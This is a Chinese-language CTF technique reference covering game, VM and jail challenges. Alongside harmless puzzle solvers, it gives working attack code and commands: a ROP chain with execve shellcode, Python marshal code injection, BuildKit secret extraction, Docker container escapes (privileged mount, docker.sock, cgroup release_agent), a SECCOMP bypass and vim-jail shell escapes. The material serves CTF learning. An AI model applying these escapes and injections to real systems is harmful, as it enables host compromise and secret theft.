# CTF Misc - 游戏、虚拟机与约束求解（第 3 部分）

## 目录
- [memfd_create 打包二进制](#memfd_create-packed-binaries)
- [多阶段交互式密码学游戏（EHAX 2026）](#multi-phase-interactive-crypto-game-ehax-2026)
- [模拟器 ROM 切换时的状态保留（BSidesSF 2026）](#emulator-rom-switching-state-preservation-bsidessf-2026)
- [Python Marshal 代码注入（iCTF 2013）](#python-marshal-code-injection-ictf-2013)
- [本福特定律频率分布绕过（iCTF 2013）](#benfords-law-frequency-distribution-bypass-ictf-2013)
- [并行连接预言机中继（Hack.lu 2015）](#parallel-connection-oracle-relay-hacklu-2015)
- [数织求解器到二维码流水线（SECCON 2015）](#nonogram-solver-to-qr-code-pipeline-seccon-2015)
- [100 囚徒问题 / 跟随循环策略（Sharif CTF 2016）](#100-prisoners-problem--cycle-following-strategy-sharif-ctf-2016)
- [通过 Emoji 标识符和 gadget 嵌入逃逸 C 代码 jail（Midnight Flag 2026）](#c-code-jail-escape-via-emoji-identifiers-and-gadget-embedding-midnight-flag-2026)
  - [第 1 步：用 emoji 构造整数](#step-1-integer-construction-from-emoji)
  - [第 2 步：通过 add eax 常量编码嵌入 gadget](#step-2-embed-gadgets-via-add-eax-constant-encoding)
  - [第 3 步：通过 push rsp; pop rsi; syscall 实现基于栈的 ROP](#step-3-stack-based-rop-via-push-rsp-pop-rsi-syscall)
  - [第 4 步：ROP 链执行 mprotect + read + shellcode](#step-4-rop-chain-to-mprotect--read--shellcode)
  - [第 5 步：用 glob 处理未知 flag 路径的 shellcode](#step-5-shellcode-with-glob-for-unknown-flag-path)
- [利用 BuildKit Daemon 获取构建密钥（BSidesSF 2026）](#buildkit-daemon-exploitation-for-build-secrets-bsidessf-2026)
- [Docker 容器逃逸技术](#docker-container-escape-techniques)
  - [特权容器突破](#privileged-container-breakout)
  - [Docker Socket 逃逸](#docker-socket-escape)
  - [基于能力的逃逸（CAP_SYS_ADMIN）](#capability-based-escape-cap_sys_admin)
  - [容器信息泄露](#container-information-leakage)
- [用 15 拼图可解性作为比特编码器（SharifCTF 8）](#15-puzzle-solvability-as-bit-encoder-sharifctf-8)
- [Levenshtein 距离预言机攻击（SunshineCTF 2016）](#levenshtein-distance-oracle-attack-sunshinectf-2016)
- [通过高位文件描述符技巧绕过 SECCOMP（33C3 CTF 2016）](#seccomp-bypass-via-high-bit-file-descriptor-trick-33c3-ctf-2016)
- [通过可执行 Python3 的自定义 vimrc 逃逸 rvim jail（BKP 2017）](#rvim-jail-escape-via-custom-vimrc-with-python3-execution-bkp-2017)
- [通过 CTRL-W F 和 netrw 文件浏览器逃逸受限 vim（TokyoWesterns 2018）](#restricted-vim-escape-via-ctrl-w-f-and-netrw-file-browser-tokyowesterns-2018)
- [通过类型强制转换绕过自定义语言中的污点分析（PlaidCTF 2018）](#taint-analysis-bypass-in-custom-language-via-type-coercion-plaidctf-2018)
- [时间压力下的碎纸文档像素边缘重组（Nuit du Hack CTF 2018）](#shredded-document-pixel-edge-reassembly-under-time-pressure-nuit-du-hack-ctf-2018)
- [参考文献](#references)

---

## memfd_create 打包二进制

```python
from Crypto.Cipher import ARC4
cipher = ARC4.new(b"key")
decrypted = cipher.decrypt(encrypted_data)
open("dumped", "wb").write(decrypted)
```

**关键洞察：** 使用 `memfd_create` 的二进制程序完全在内存中执行 payload，磁盘上不留文件。在 `fexecve` 之前，通过 hook `memfd_create` 或转储 `/proc/pid/fd/` 条目来截获解密后的 payload，然后按常规分析转储出的二进制。

---

## 多阶段交互式密码学游戏（EHAX 2026）

**模式（The Architect's Gambit）：** 服务器给出一个多阶段挑战，结合了密码学、博弈论和承诺-揭示（commitment-reveal）协议。

**阶段结构：**
1. **阶段 1（AES-ECB 解密）：** 用给出的密钥解密堆（pile）数值。根据游戏状态判断胜者。
2. **阶段 2（使用派生密钥的 AES-CBC）：** 密钥由阶段 1 的结果通过 SHA-256 链派生。解密以获得游戏参数。
3. **阶段 3（交互式对局）：** 在组合游戏中走出最优着法，并受承诺-揭示协议约束。

**承诺-揭示（HMAC 绑定）：**
```python
import hmac, hashlib

def compute_binding_token(session_nonce, answer):
    """Server verifies your answer commitment before revealing result."""
    message = f"answer:{answer}".encode()
    return hmac.new(session_nonce, message, hashlib.sha256).hexdigest()

# Flow: send token first, then server reveals state, then send answer
# Server checks: HMAC(nonce, answer) == your_token
# Prevents changing your answer after seeing the state
```

**用于游戏消耗计算的 GF(2^8) 算术：**
```python
# Galois Field GF(256) used in some game mechanics (Nim variants)
# Nim-value XOR determines winning/losing positions

def gf256_mul(a, b, poly=0x11b):
    """Multiply in GF(2^8) with irreducible polynomial."""
    result = 0
    while b:
        if b & 1:
            result ^= a
        a <<= 1
        if a & 0x100:
            a ^= poly
        b >>= 1
    return result

# Nim game with GF(256) move rules:
# Position is losing if Nim-value (XOR of pile Grundy values) is 0
# Optimal move: find pile where removing stones makes XOR sum = 0
```

**博弈树记忆化（用 C++ 提升性能）：**
```python
# Python too slow for large state spaces — use C++ with memoization
# State compression: encode all pile sizes into single integer
# Cache: unordered_map<state_t, bool> for win/loss determination

# Python fallback for small games:
from functools import lru_cache

@lru_cache(maxsize=None)
def is_winning(state):
    """Returns True if current player can force a win."""
    state = tuple(sorted(state))  # Normalize for caching
    for move in generate_moves(state):
        next_state = apply_move(state, move)
        if not is_winning(next_state):
            return True  # Found a move that puts opponent in losing position
    return False  # All moves lead to opponent winning
```

**关键洞察：**
- 多阶段挑战需要按顺序解决每个阶段——每个阶段的输出作为下一阶段的输入
- HMAC 承诺-揭示机制可防止猜测；必须计算出正确答案
- GF(256) Nim 变体需要 Sprague-Grundy 理论，而非暴力破解
- 当 Python 递归太慢（>10s）时，用 C++ 重写游戏求解器，采用状态压缩和记忆化

---

## 模拟器 ROM 切换时的状态保留（BSidesSF 2026）

**模式（wromwarp）：** 在模拟器调试器中，`/load` 命令可能只替换 ROM 程序而保留 CPU 状态（寄存器、RAM、程序计数器）。通过在特定 PC 值处切换 ROM，可以利用不同程序中的指令执行任意指令序列。

**关键洞察：** 通过模拟器调试接口加载新 ROM 时，CPU 状态（寄存器、RAM、PC）保持不变，只有程序内存（ROM）被替换。这意味着：
- 如果 ROM A 已将秘密数据加载到 RAM 中某些地址
- 而 ROM B 在与 ROM A 执行暂停处相同的 PC 上有一条 `display` 指令
- 此时加载 ROM B，CPU 会执行 ROM B 的指令（display），并作用于 ROM A 的数据（秘密）

**利用工作流：**
```text
1. Load ROM_A (contains INIT that loads secret into RAM)
2. Step through ROM_A until secret data is in RAM
3. Note the current PC value
4. /load ROM_B (PC, registers, RAM all preserved)
5. ROM_B has a "display memory" instruction at the current PC
6. Step → executes ROM_B's display instruction, showing ROM_A's secret data
```

**实际示例：**
```python
from pwn import *

p = remote('target', port)

# Load first ROM that initializes secret data
p.sendlineafter('> ', '/load rom_init.bin')
# Step until secret is in memory (determined by analysis)
for _ in range(42):
    p.sendlineafter('> ', '/step')

# Switch to ROM that displays memory at current PC
p.sendlineafter('> ', '/load rom_display.bin')
p.sendlineafter('> ', '/step')

# Read the leaked secret
flag = p.recvline().strip()
print(f"Flag: {flag}")
```

**识别时机：**
- 模拟器/调试器题目带有 `/load`、`/step`、`/run`、`/dump` 命令
- 提供了多个 ROM 文件
- 一个 ROM 初始化受保护内存，另一个具有显示/输出能力
- 题目提到 "ROM switching"、"hot swap" 或 "state preservation"

**关键经验：**
- 加载 ROM 时不重置 CPU 状态的模拟器调试接口会造成状态混合漏洞
- 通过在正确的 PC 值处加载，把不同程序中的指令组合起来
- 受保护内存（在某个 ROM 的上下文中只读）可通过另一个 ROM 的 display 指令访问

**参考：** BSidesSF 2026 "wromwarp"

---

## Python Marshal 代码注入（iCTF 2013）

**模式：** 服务器反序列化 base64 编码的 `marshal` 数据并将其作为 Python 函数执行。通过序列化的函数代码对象注入任意代码。

```python
import marshal, types, base64

# Craft payload function that exfiltrates data over the socket
payload = lambda sock: sock.send(globals()['flag'].encode())

# Serialize the function's code object
serialized = base64.b64encode(marshal.dumps(payload.__code__)).decode()

# Server-side execution pattern:
# func = types.FunctionType(marshal.loads(base64.b64decode(data)), globals())
# func(client_socket)
```

**关键洞察：** `marshal.loads()` 和 `pickle.loads()` 一样危险——它会反序列化任意 Python 代码对象。与 pickle 不同，marshal 很少被沙箱化。被注入的函数运行时可以访问服务器的 `globals()`，从而通过 socket 连接外带 flag。

---

## 本福特定律频率分布绕过（iCTF 2013）

**模式：** 服务器验证输入数字频率是否符合本福特定律分布（±5% 容差）。构造具有正确数字分布的输入以通过检查。

```python
import random

# Benford's Law: P(d) = log10(1 + 1/d) for leading digit d (1-9)
import math; benford = {d: 100 * math.log10(1 + 1/d) for d in range(1, 10)}
# Approx: 1→30%, 2→18%, 3→12%, 4→10%, 5→8%, 6→7%, 7→6%, 8→5%, 9→5%

def generate_benford_compliant(length=1000):
    digits = []
    for d, pct in benford.items():
        digits.extend([str(d)] * int(length * pct / 100))
    random.shuffle(digits)
    return ''.join(digits[:length])
```

**关键洞察：** 本福特定律描述自然出现数据集中首位数字的频率。如果服务验证数字分布，应生成符合分布的输入，而非随机数字。容差通常为 ±5%，因此近似百分比即可奏效。

---

## 并行连接预言机中继（Hack.lu 2015）

当服务器生成确定性序列并提供反馈时，可利用多个同时连接来共享答案：

1. 以相同时间（相同的 PRNG 种子）打开 N+1 个连接
2. 每轮牺牲一个连接来探知正确答案
3. 通过同步把发现的答案中继给其余连接

```python
import threading

NUM_CONNECTIONS = 101
barriers = [threading.Barrier(NUM_CONNECTIONS - i) for i in range(100)]
correct_answers = [None] * 100

def worker(index, sock):
    for round_num in range(100):
        barriers[round_num].wait()  # Synchronize all threads

        if index == round_num:
            # This thread sacrifices itself to probe
            for guess in range(100):
                sock.send(str(guess).encode())
                response = sock.recv(1024)
                if b'correct' in response:
                    correct_answers[round_num] = guess
                    break
        else:
            # Wait for oracle thread to find answer
            barriers[round_num].wait()
            sock.send(str(correct_answers[round_num]).encode())

threads = [threading.Thread(target=worker, args=(i, connections[i])) for i in range(NUM_CONNECTIONS)]
for t in threads: t.start()
```

**关键洞察：** 适用于多个连接共享状态（连接时间相同导致相同 PRNG 种子）的任何服务。牺牲模式确保至少有一个连接能挺过所有轮次。

---

## 数织求解器到二维码流水线（SECCON 2015）

自动化求解会产生二维码的数织（nonogram）谜题：

1. 从 Web 界面**解析约束**（用 BeautifulSoup 处理 HTML 表格）
2. 使用外部求解器或约束传播**求解数织**
3. **渲染为图像**并解码二维码

```python
from PIL import Image
import subprocess, qrtools

# Parse row/column constraints from HTML
rows = parse_constraints(html, 'rows')   # [[3,1], [2,2], ...]
cols = parse_constraints(html, 'cols')

# Feed to nonogram solver (e.g., nonogram-0.9)
solver_input = format_for_solver(rows, cols)
result = subprocess.run(['./nonogram'], input=solver_input, capture_output=True)

# Convert text grid to QR image
grid = parse_solver_output(result.stdout)
cell_size = 10
img = Image.new('RGB', (len(grid[0]) * cell_size, len(grid) * cell_size), 'white')
# Draw black cells where grid == '#'

# Decode QR
qr = qrtools.QR()
qr.decode('qrcode.png')
answer = qr.data
```

**关键洞察：** 数织求解器有现成的命令行工具。关键难点在于解析 Web 界面并把输出转换为有效的二维码图像。在二维码周围添加静区（白色边框）以确保可靠解码。

---

## 100 囚徒问题 / 跟随循环策略（Sharif CTF 2016）

经典的 100 囚徒问题会以"不可能完成"的概率游戏形式出现在 CTF 题目中：

- N 名囚徒每人打开 N/2 个盒子寻找自己的编号
- 所有人都成功，团队才能获胜
- 最优策略：跟随置换循环（成功率约 31%）

```python
def solve_prisoners(boxes):
    """Follow cycle starting from own number"""
    N = len(boxes)
    results = []
    for prisoner in range(N):
        current = prisoner
        found = False
        for _ in range(N // 2):
            if boxes[current] == prisoner:
                found = True
                break
            current = boxes[current]  # Follow the cycle
        results.append(found)
    return all(results)
```

**关键洞察：** 随机策略的成功概率为 (1/2)^N ≈ 0。当 N 较大时，跟随循环策略的成功概率为 1 - ln(2) ≈ 0.3069。只要存在长度超过 N/2 的循环，游戏就会失败。如果盒子排列已知，可预先检查循环长度。

---

## 通过 Emoji 标识符和 gadget 嵌入逃逸 C 代码 jail（Midnight Flag 2026）

利用 GCC 的 Unicode 标识符支持，并在算术常量中嵌入机器码 gadget，从而逃逸一个禁止所有字母数字字符、空白字符和大多数运算符的 C 代码 jail。

**约束：** 只允许 `(){}[];,=.+*%@#~` 和 emoji。不允许字母、数字、空白、引号或 `?&!|$<>^:/-`。

### 第 1 步：用 emoji 构造整数

GCC 允许把 emoji 用作标识符。`(😃==😃)` 是编译期常量 `1`。通过加法和乘法构造任意整数：

```c
// Building 15: 3 * (2*2 + 1)
((😃==😃)+(😃==😃)+(😃==😃))*(((😃==😃)+(😃==😃))*((😃==😃)+(😃==😃))+(😃==😃))
```

### 第 2 步：通过 add eax 常量编码嵌入 gadget

在 `-O0` 下，`var = var + CONSTANT` 会编译为 `05 XX XX XX XX`（add eax, imm32）。跳转到 offset+1 处即可把常量字节作为指令执行：

| 目标字节 | 指令 | 常量（十进制） |
|---|---|---|
| `0f 05 c3` | syscall; ret | 12780815 |
| `58 c3` | pop rax; ret | 50008 |
| `5f c3` | pop rdi; ret | 50015 |
| `5a c3` | pop rdx; ret | 50010 |
| `5e c3` | pop rsi; ret | 50014 |
| `54 5e 0f 05` | push rsp; pop rsi; syscall | 84893268 |

```c
// Each gadget function embeds one instruction sequence:
😇(){😼=😼+<12780815_as_emoji_expr>;}  // syscall; ret at 😇+15
```

### 第 3 步：通过 push rsp; pop rsi; syscall 实现基于栈的 ROP

调用 `push rsp; pop rsi; syscall` gadget，传入 `sys_read` 参数，把 ROP 链直接写到栈上的返回地址处：

```c
// (gadget_func + 15)(stdin=0, buf=ignored_rsp_used, len=4096)
😀(){(😃+<15_expr>)(😷,😸,<4096_expr>);}
```

`push rsp` 捕获返回地址所在位置，`pop rsi` 将其设为读取缓冲区，随后 `syscall` 把攻击者输入读取到栈上。

### 第 4 步：ROP 链执行 mprotect + read + shellcode

```python
from pwn import *

rop = flat([
    0xdeadbeef,      # consumed by pop rbp
    POP_RAX, 10,     # sys_mprotect
    POP_RDI, 0x404000,
    POP_RSI, 0x2000,
    POP_RDX, 7,      # PROT_READ|WRITE|EXEC
    SYSCALL_RET,
    POP_RAX, 0,      # sys_read
    POP_RDI, 0,      # stdin
    POP_RSI, 0x404020,
    POP_RDX, 0x200,
    SYSCALL_RET,
    0x404020,         # jump to shellcode
])
```

### 第 5 步：用 glob 处理未知 flag 路径的 shellcode

```python
# execve("/bin/sh", ["/bin/sh", "-c", "cat /flag*"], NULL)
shellcode = asm(shellcraft.execve("/bin/sh", ["/bin/sh", "-c", "cat /flag*"]))
```

**关键洞察：** GCC 的 `-static -nostartfiles -nostdlib` 会产生地址确定（无 ASLR）的最小化二进制。每个 emoji 函数都落在可预测的地址（0x401000、0x40101c，...）。`add eax, imm32` 编码是关键原语——任意 4 字节 gadget 序列都可以作为算术常量嵌入合法的 C 表达式。

**需关注的编译选项：** `-nostartfiles -nostdlib -static` 表示无 libc、无 CRT、布局确定——非常适合硬编码地址的利用。

---

## 利用 BuildKit Daemon 获取构建密钥（BSidesSF 2026）

**模式（builds-as-a-service）：** 赛题接受 Dockerfile 并对其进行构建。构建环境使用 Docker BuildKit，并通过 `--mount=type=secret,id=flag` 在构建期间注入密钥。暴露的 BuildKit daemon（tcp://127.0.0.1:1234）允许提交嵌套构建请求来挂载并读取该密钥。

**攻击（两阶段 Dockerfile）：**

阶段 1——提交一个安装 `buildctl` 并触发嵌套构建的 Dockerfile：
```dockerfile
FROM moby/buildkit:v0.17.1-rootless
COPY Dockerfile.exploit /tmp/Dockerfile
RUN <<'EOF'
buildctl --addr tcp://127.0.0.1:1234 build \
  --frontend dockerfile.v0 \
  --local context=/tmp --local dockerfile=/tmp \
  --opt filename=Dockerfile.exploit \
  --progress plain 2>&1; false
EOF
```

阶段 2——嵌套的 Dockerfile（`Dockerfile.exploit`）挂载并读取密钥：
```dockerfile
FROM alpine
RUN --mount=type=secret,id=flag cat /run/secrets/flag; false
```

**为什么用 `; false`：** 强制产生非零退出码，从而使 BuildKit 把完整的构建输出（包括 flag）转储到 stderr。否则，成功的构建可能抑制中间输出。

**关键洞察：** BuildKit 在 localhost 上的 gRPC API 默认无认证。同一网络命名空间中运行的任何容器都可以提交构建请求。`--mount=type=secret` 机制是为构建期密钥设计的，但它依赖于 daemon 不可访问——一旦 daemon 暴露，任何构建都可以请求任何密钥。

**替代方案：** 如果 `buildctl` 不可用，可直接使用 BuildKit gRPC API：
```python
# buildctl du / buildctl debug workers  — enumerate available workers
# buildctl build --progress=plain — trace build output
```

**识别时机：** 赛题提供 Dockerfile 上传/构建服务。留意 BuildKit 特性（`--mount=type=secret`、`BUILDKIT_INLINE_CACHE`、`# syntax=` 指令）。检查构建出的容器内部能否访问构建 daemon。

**现实意义：** 这反映了真实的 CI/CD 供应链攻击：构建系统向不受信任的构建步骤暴露密钥。GitHub Actions、GitLab CI 和 Jenkins 都有类似的密钥注入机制。

**参考：** BSidesSF 2026 "builds-as-a-service"

---

## Docker 容器逃逸技术

### 特权容器突破

以 `--privileged` 启动的容器拥有全部 Linux capabilities，并可访问宿主机设备。挂载宿主机文件系统并 chroot：

```bash
# List host disks
fdisk -l
# Mount host root filesystem
mkdir /mnt/host && mount /dev/sda1 /mnt/host
# Chroot to host
chroot /mnt/host /bin/bash
# Or via nsenter (requires PID 1 on host)
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash
```

### Docker Socket 逃逸

如果容器内挂载了 `/var/run/docker.sock`，可以创建一个挂载宿主机根目录的新特权容器：

```bash
# Check for socket
ls -la /var/run/docker.sock
# Escape: create privileged container with host root mounted
docker run -v /:/mnt/host --rm -it alpine chroot /mnt/host /bin/bash
# Or via API if docker CLI unavailable:
curl -s --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/containers/create" \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["/bin/sh"],"Binds":["/:/mnt"],"Privileged":true}'
```

### 基于能力的逃逸（CAP_SYS_ADMIN）

拥有 `CAP_SYS_ADMIN` 时，利用 cgroup release_agent 在宿主机上执行命令：

```bash
# Create cgroup, set release_agent to host command
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
echo '#!/bin/sh' > /cmd && echo 'cat /flag > /tmp/cgrp/x/flag' >> /cmd && chmod +x /cmd
echo $$ > /tmp/cgrp/x/cgroup.procs  # Trigger release_agent
```

### 容器信息泄露

即使无法逃逸，容器也会泄露宿主机信息：
- `/proc/self/cgroup`——容器 ID
- `/proc/mounts`——overlayfs 的 `upperdir` 会暴露宿主机路径
- `/sys/kernel/slab/*/cgroup/`——其他容器 ID（cgroup 调试信息）
- `/proc/1/environ`——容器启动时的环境变量

**关键洞察：** 首先检查 `--privileged` 标志、挂载的 socket（`docker.sock`）和 capabilities（`capsh --print`）。Privileged = 立即逃逸。Socket = 创建新的特权容器。CAP_SYS_ADMIN = cgroup release_agent。如果都没有，则专注于信息泄露和应用层逃逸。

---

## 用 15 拼图可解性作为比特编码器（SharifCTF 8）

128 个 15 拼图编码了 flag 的 128 位。若拼图可解则该位为 1，不可解则为 0：

```python
def is_solvable(grid):
    # Count inversions (pairs where a > b and a appears before b)
    flat = [x for row in grid for x in row if x != 0]
    inversions = sum(1 for i in range(len(flat))
                     for j in range(i+1, len(flat)) if flat[i] > flat[j])
    # For 4x4: solvable iff inversions + blank_row_from_bottom is even
    blank_row = next(i for i, row in enumerate(grid) if 0 in row)
    blank_from_bottom = len(grid) - 1 - blank_row
    return (inversions + blank_from_bottom) % 2 == 0

flag_bits = ''.join('1' if is_solvable(puzzle) else '0' for puzzle in puzzles)
flag = bytes(int(flag_bits[i:i+8], 2) for i in range(0, len(flag_bits), 8))
```

**关键洞察：** 15 拼图有一个不变量：所有排列中恰好有一半是可解的。拼图的可解性取决于逆序数加上空白块距底部行数的奇偶性。这自然地为每个拼图提供 1 比特编码。当赛题给出许多没有明显目标的拼图实例时，检查其可解性是否编码了二进制数据。拼图数量是 8 的倍数强烈暗示比特编码。

---

## 通过类型强制转换绕过自定义语言中的污点分析（PlaidCTF 2018）

**模式：** 在一个带有保密/污点系统的类 ML 自定义语言中，if 表达式的保密性取决于返回类型，而非条件。把有副作用的代码包装成函数，强制转换为 private 类型，再根据私有 flag 位用 if 语句在哑函数和泄露函数之间选择。纯度检查器不会分析函数内部。

```ml
(* pupper variant: if condition's secrecy doesn't propagate to return *)
let leaked = ref 0 in
let test = fn (bit : int) =>
  if !secret < bit then ()
  else (secret := !secret - bit; leaked := !leaked + bit)
in
test 128; test 64; test 32; test 16; test 8; test 4; test 2; test 1;
!leaked  (* public int that reveals private byte *)

(* doggo variant: function coercion hides side effects *)
let ignore = (fn (bit : int) => () :> private unit) :> private (int -> private unit) in
let incr = (fn (bit : int) => (leaked := !leaked + bit) :> private unit)
           :> private (int -> private unit) in
(if !secret < bit then ignore else incr) bit
(* if returns private function type, but selected function modifies public ref *)
```

**关键洞察：** 信息流类型系统通常在表达式层面而非数据流层面检查保密标签。如果返回类型匹配但副作用不同，类型检查器会认为通过，而私有数据却通过公开可变引用泄露出去。两种常见绕过：(1) if 条件的保密性未传播到分支；(2) 函数类型强制转换隐藏可变副作用。

---

## 时间压力下的碎纸文档像素边缘重组（Nuit du Hack CTF 2018）

**模式：** 需要在 10 秒时限内重组 100 条碎纸带。通过 token 位置检测朝向，用像素暗度位掩码计算边缘相似度，按相邻边缘 XOR/汉明距离最小化贪心放置纸带，然后进行 OCR。

```python
from PIL import Image
import pytesseract

class Strip:
    def __init__(self, img):
        self.img = img
        w, h = img.size
        self.trace_first = 0  # left edge bitmask
        self.trace_last = 0   # right edge bitmask
        for y in range(h):
            # Dark pixel (sum < 765) = bit set at position y
            self.trace_first |= (1 if sum(img.getpixel((0, y))) < 765 else 0) << y
            self.trace_last |= (1 if sum(img.getpixel((w-1, y))) < 765 else 0) << y

def edge_distance(strip_a, strip_b):
    """Hamming distance between right edge of A and left edge of B"""
    return bin(strip_a.trace_last ^ strip_b.trace_first).count('1')

# Greedy placement: for each position, pick the strip with minimum edge distance
```

**关键洞察：** 碎纸带在切割边界处共享边缘像素。把每条纸带的左右边缘编码为二进制位掩码（暗=1，亮=0），再用 XOR + popcount（汉明距离）寻找最匹配的相邻纸带。采用边缘距离度量的贪心放置可在毫秒级完成文档重组。

---

## 参考文献
- EHAX 2026 "The Architect's Gambit"：多阶段 AES + HMAC + GF(256) Nim
- BSidesSF 2026 "wromwarp"：模拟器 ROM 切换状态保留
- iCTF 2013：Python marshal 代码注入、本福特定律绕过
- Hack.lu 2015：并行连接预言机中继
- SECCON 2015：数织求解器到二维码流水线
- Sharif CTF 2016：100 囚徒问题 / 跟随循环策略
- SharifCTF 8：15 拼图可解性作为比特编码器
- Midnight Flag 2026：通过 emoji 标识符逃逸 C 代码 jail
- BSidesSF 2026 "builds-as-a-service"：BuildKit daemon 构建密钥利用
- SunshineCTF 2016：Levenshtein 距离预言机攻击
- PlaidCTF 2018：通过自定义语言中的类型强制转换绕过污点分析
- Nuit du Hack CTF 2018：碎纸文档像素边缘重组

---

## Levenshtein 距离预言机攻击（SunshineCTF 2016）

预言机返回猜测与秘密之间的编辑距离。攻击策略：

1. **确定长度：** 提交空字符串，距离 = 秘密长度
2. **识别存在的字符：** 提交单个字符的重复串（例如 "aaaa..."），距离 = len - count_of_that_char
3. **定位位置：** 二分搜索——一半位置填入已知存在的字符，一半填入已知不存在的字符，根据距离变化缩小范围

```python
# Determine which chars are present
for c in string.printable:
    d = oracle(c * length)
    count = length - d  # Number of times c appears
    if count > 0:
        chars[c] = count
```

**关键洞察：** 将编辑距离作为侧信道。通过 Levenshtein 反馈，二分搜索可在 O(n log n) 次查询中定位字符位置。

---

## 通过高位文件描述符技巧绕过 SECCOMP（33C3 CTF 2016）

**模式（tea）：** SECCOMP 过滤器阻止对 fd 0、1、2（stdin/stdout/stderr）调用 `close(fd)`。绕过方法：`close(0x8000000000000002)` 能通过 64 位比较（不等于 2），但内核会把 fd 参数截断为 32 位，实际关闭的是 fd 2。这释放了 fd 2，因此下一次 `open()` 会返回 fd 2。此时 `write(2, ...)` 会写入新打开的文件而非 stderr，而 SECCOMP 允许这样做，因为从未显式禁止对 fd 2 的 write。

```c
// SECCOMP rule: deny close(fd) where fd == 0 || fd == 1 || fd == 2
// Bypass: close with high-bit set
close(0x8000000000000002);  // SECCOMP sees fd != 2 (64-bit compare) -> ALLOW
// Kernel: fd = (int)(0x8000000000000002) = 2 -> closes fd 2

open("/proc/self/mem", O_WRONLY);  // returns fd 2 (lowest available)
// Now write to /proc/self/mem via fd 2 to modify parent process memory
```

**关键洞察：** SECCOMP BPF 作用于原始 64 位系统调用参数，但内核的 `close()` 实现会强制转换为 `int`（32 位）。设置第 63 位会改变 64 位值，同时保留 32 位截断后的结果。SECCOMP 过滤器与内核系统调用处理函数之间的这种类型/位宽不匹配是一种通用的绕过模式——对于任何被过滤的系统调用，都要检查参数位宽。

---

## 通过可执行 Python3 的自定义 vimrc 逃逸 rvim jail（BKP 2017）

**模式（vimjail）：** `rvim`（受限 vim）会阻止 `:!`、`:shell` 等命令执行。然而，`rvim -u custom_vimrc` 会加载用户指定的 vimrc 文件，而它在限制完全生效之前就会执行。如果 `rvim` 通过 `sudo -u targetuser` 运行，vimrc 中可以包含 `:python3 import os; os.system("cmd")`，从而以目标用户身份执行命令。

```bash
# Create malicious vimrc
cat > /tmp/evil_vimrc << 'EOF'
:python3 import os; os.system("/home/ctfuser/flagReader /.flag")
:q!
EOF

# Launch rvim with custom vimrc as target user
sudo -u secretuser rvim -u /tmp/evil_vimrc /dev/null

# Alternative: interactive escape once inside rvim
:py3 import os; os.system("/bin/bash")
```

**关键洞察：** `rvim` 会限制 shell 命令（`:!cmd`），但 Python/Lua/Ruby 接口仍然可用。`:python3` 或 `:py3` 命令可执行任意 Python 代码，包括 `os.system()`。如果 vim 编译时启用了 `+python3`，这可以绕过所有 shell 限制。用 `:version` 检查是否含 `+python3`、`+lua` 或 `+ruby`——任何脚本接口都能逃逸该 jail。

---

## 通过 CTRL-W F 和 netrw 文件浏览器逃逸受限 vim（TokyoWesterns 2018）

**模式：** 一个 vim jail 阻止了 `:`、`Q`、`g` 以及脚本接口（`:py`、`:lua`、`:ruby`），但仍保留普通模式导航命令。按下 `CTRL-W` 后再按 `F`（大写）——vim 会分割出新窗口，并在光标下的路径上打开 netrw 文件浏览器。在 netrw 中你可以像浏览目录列表一样导航，无需任何 `:` 命令即可读取任意文件。

```text
# Keystrokes (no ex commands required)
:   — blocked
CTRL-W F    — splits window, opens current path as netrw buffer
j / k       — navigate entries
Enter       — read selected file into a new buffer

# If you need to run a command and `:` is banned, put the cursor on a keyword
# such as `ls` and press K — vim opens the man page, then inside the man page
# you can press `!` and get a shell prompt.
```

**关键洞察：** vim 的受限模式只覆盖基于 `:` 的 ex 命令；普通模式的文件浏览器（`netrw`）、man 手册查询（`K`）和帮助（`<C-w>gF`）接口仍然敞开。任何通过 `:set modifiable`、禁用 `:!` 或封锁命令行来实施"受限 vim"的二进制，都可以用 CTRL-W F、K 或 gF 之一轻松绕过。审计 vim 沙箱时，始终先测试这三个普通模式原语。

**参考：** TokyoWesterns CTF 4th 2018——vimshell，writeup 11269

---

参见 [games-and-vms-4.md](games-and-vms-4.md)，了解 2018 年代的补充内容（XSLT VM、JS 边界情况、时间预言机、OEIS、二维码重组、数学递推、CAPTCHA 求解器、esolang 多态文件、bytebeat）。


另见：[games-and-vms.md](games-and-vms.md)，了解 WASM 补丁、Roblox place 文件逆向、PyInstaller 提取、marshal 分析、Python 环境 RCE、Z3 约束求解、K8s RBAC 绕过、浮点精度利用以及自定义汇编语言沙箱逃逸。

另见：[games-and-vms-2.md](games-and-vms-2.md)，了解 cookie 检查点暴力破解、Flask cookie 游戏状态泄露、WebSocket 游戏操纵、服务器仅时间验证绕过、De Bruijn 序列、Brainfuck 插桩以及 WASM 内存操纵。
